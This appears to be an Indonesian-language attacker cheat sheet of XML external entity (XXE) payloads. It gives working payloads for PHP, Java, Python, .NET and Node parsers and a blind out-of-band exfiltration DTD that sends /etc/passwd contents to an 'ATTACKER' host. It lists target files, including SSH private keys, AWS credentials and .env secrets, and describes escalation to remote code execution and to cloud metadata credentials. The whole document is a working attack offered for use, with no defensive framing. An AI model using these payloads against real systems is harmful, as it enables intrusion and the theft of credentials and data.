# payload-xxe.md — payload per parser dan jalur eskalasi

`file:///etc/hostname` dipakai sebagai bukti minimal karena stabil, pendek, dan hampir selalu terbaca.

## PHP — simplexml / DOMDocument

```xml
<?xml version="1.0"?><!DOCTYPE o [<!ENTITY x SYSTEM "file:///etc/hostname">]><order><id>&x;</id></order>
```

```xml
<?xml version="1.0"?><!DOCTYPE o [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/.env">]><order><id>&x;</id></order>
```

Catatan: `simplexml_load_string($x)` polos tidak menyubstitusi; butuh `LIBXML_NOENT`.
`DOMDocument::loadXML($x, LIBXML_NOENT)` sama; `LIBXML_DTDLOAD` hanya untuk DTD eksternal.

## Parameter entity (dipakai saat isi harus masuk ke DTD / blind)

```xml
<?xml version="1.0"?><!DOCTYPE o [<!ENTITY % p SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"> %p;]><order><id>ok</id></order>
```

## Blind / OOB (bila respons tidak memantulkan)

```xml
<?xml version="1.0"?><!DOCTYPE o [<!ENTITY % f SYSTEM "http://ATTACKER/f.dtd"> %f;]><order><id>&exfil;</id></order>
```

`f.dtd` di server penyerang:

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/?d=%file;'>">
%e;
```

Butuh `LIBXML_NONET` **tidak** dipasang; kalau NONET ada, OOB http mati dan hanya file:// yang tersisa.

## Bahasa lain (pola sama, API beda)

- **Java**: `DocumentBuilderFactory` tanpa `setFeature("...disallow-doctype-decl", true)` →
  `<!ENTITY x SYSTEM "file:///etc/passwd">`; JAXB aman-samar (CVE-2026-92877).
- **Python**: `lxml.etree.parse(..., parser=etree.XMLParser(resolve_entities=True))`,
  `xml.sax` / `ElementTree` bergantung build.
- **.NET**: `XmlReaderSettings { DtdProcessing = Parse, XmlResolver = new XmlUrlResolver() }`.
- **Node**: `libxmljs` / `sax` — cek opsi `resolveEntities` / `externalEntities`.

## Sasaran berkas yang layak diambil

```
/etc/hostname /etc/passwd /etc/hosts            # bukti
/var/www/html/.env /var/www/html/config.php     # kredensial
/proc/self/environ /proc/self/cmdline           # rahasia proses
/home/*/.ssh/id_rsa /root/.aws/credentials
```

## Eskalasi

1. Berkas kredensial → login panel/DB → RCE.
2. `php://filter/convert.base64-encode` untuk berkas non-XML (biner, berisi `<`/`&`).
3. `expect://id` bila ekstensi expect terpasang → RCE langsung.
4. `http://169.254.169.254/latest/meta-data/` bila NONET absen → kredensial cloud.
5. `gopher://`/`jar:` (Java) untuk pivot protokol.

## Salah bentuk yang sering menggagalkan

- Entitas ditaruh di atribut (`<id a="&x;">`) — SimpleXML sering tidak menyubstitusi; pakai text node.
- `&x;` di dalam CDATA tidak pernah disubstitusi.
- DTD ditulis setelah root element.
- `-d` alih-alih `--data-binary` (newline DTD hilang → parse error).
